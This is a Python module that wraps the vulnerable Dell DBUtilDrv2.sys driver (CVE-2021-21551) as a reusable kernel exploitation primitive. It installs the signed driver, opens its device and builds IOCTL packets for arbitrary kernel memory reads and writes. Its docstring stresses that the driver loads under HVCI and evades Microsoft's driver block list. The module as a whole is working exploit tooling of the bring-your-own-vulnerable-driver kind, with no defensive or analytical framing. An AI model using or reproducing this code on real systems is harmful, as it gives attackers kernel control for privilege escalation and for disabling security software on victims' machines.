"""DBUtilDrv2.sys interface: install, open device, kernel read/write, remove.

Based on the dellicious PoC (Rapid7) and the CVE-2021-21551 analysis:

  * device:       backslash-backslash . backslash DBUtil_2_5 (\\\\.\\DBUtil_2_5)
  * read  IOCTL:  0x9B0C1EC4   (packet: [junk, address, offset, out-buffer])
  * write IOCTL:  0x9B0C1EC8   (packet: [junk, address, offset, data])

The handler performs a memmove of `packet_size - 0x18` bytes between the
supplied kernel address and the user buffer, giving an arbitrary-size
kernel read/write primitive. Works with version 2.5 and (incompletely
fixed) 2.7 of the driver.

The driver is WHQL-signed ("Microsoft Windows Hardware Compatibility
Publisher"), loads with HVCI/Memory-Integrity enabled and is not on the
Microsoft recommended driver block list (verified 2026-12 against
aka.ms/VulnerableDriverBlockList).
"""

from __future__ import annotations

import hashlib
import os
from dataclasses import dataclass
from typing import Optional

from . import winapi

DEVICE_PATH = r"\\.\DBUtil_2_5"

IOCTL_READ = 0x9B0C1EC4
IOCTL_WRITE = 0x9B0C1EC8

# Known-good samples (LOLDrivers: id bb808089-5857-4df2-8998-753a7106cb44)
KNOWN_HASHES = {
    # DBUtilDrv2.sys 2.5 (2019-11-19)
    "2e6b339597a89e875f175023ed952aaac64e9d20d457bbc07acf1586e7fe2df8",
    # DBUtilDrv2.sys 2.7 (2021-05-06)
    "71fe5af0f1564dc187eea8d59c0fbc897712afa07d18316d2080330ba17cf009",
}

_PACKET_HEADER = 0x18  # [junk(8), address(8), offset(8)]


class DBUtilError(RuntimeError):
    pass


@dataclass
class _Installed:
    devinfo: int
    devinfo_data: object


class DBUtil:
    """Lifecycle manager for the DBUtilDrv2 kernel read/write primitive."""

    def __init__(self, sys_path: str, inf_path: Optional[str] = None):
        self.sys_path = os.path.abspath(sys_path)
        self.inf_path = os.path.abspath(inf_path) if inf_path else \
            os.path.splitext(self.sys_path)[0] + ".inf"
        self._handle: Optional[int] = None
        self._installed: Optional[_Installed] = None

    # -- integrity ---------------------------------------------------------

    def verify_hash(self) -> str:
        h = hashlib.sha256()
        with open(self.sys_path, "rb") as f:
            for chunk in iter(lambda: f.read(1 << 20), b""):
                h.update(chunk)
        digest = h.hexdigest()
        if digest not in KNOWN_HASHES:
            raise DBUtilError(
                f"{os.path.basename(self.sys_path)}: unknown SHA256 {digest}. "
                "Refusing to load an unverified driver binary.")
        return digest

    # -- lifecycle ---------------------------------------------------------

    def install(self) -> None:
        if not os.path.isfile(self.sys_path):
            raise DBUtilError(f"driver not found: {self.sys_path}")
        if not os.path.isfile(self.inf_path):
            raise DBUtilError(f"inf not found: {self.inf_path}")
        self._installed = _Installed(*winapi.install_driver(self.inf_path))

    def open(self) -> None:
        self._handle = winapi.create_file(DEVICE_PATH)

    def close(self) -> None:
        if self._handle is not None:
            winapi.close_handle(self._handle)
            self._handle = None

    def remove(self) -> None:
        if self._installed is not None:
            winapi.remove_driver(self._installed.devinfo,
                                 self._installed.devinfo_data)
            self._installed = None

    def __enter__(self) -> "DBUtil":
        self.verify_hash()
        self.install()
        self.open()
        return self

    def __exit__(self, exc_type, exc, tb) -> None:
        try:
            self.close()
        finally:
            try:
                self.remove()
            except OSError:
                pass

    # -- primitive ---------------------------------------------------------

    def read(self, address: int, size: int) -> bytes:
        """Arbitrary-size kernel virtual memory read."""
        if size <= 0:
            return b""
        packet = (0).to_bytes(8, "little") + \
                 address.to_bytes(8, "little") + \
                 (0).to_bytes(8, "little") + \
                 b"\x00" * size
        resp = winapi.device_io_control(self._handle, IOCTL_READ,
                                        packet, len(packet))
        if len(resp) < size:
            raise DBUtilError(f"short read: {len(resp)} of {size} bytes")
        return resp[:size]

    def read_u64(self, address: int) -> int:
        return int.from_bytes(self.read(address, 8), "little")

    def write(self, address: int, data: bytes) -> None:
        """Arbitrary-size kernel virtual memory write."""
        packet = (0).to_bytes(8, "little") + \
                 address.to_bytes(8, "little") + \
                 (0).to_bytes(8, "little") + \
                 data
        winapi.device_io_control(self._handle, IOCTL_WRITE, packet, 0x18 + 0)
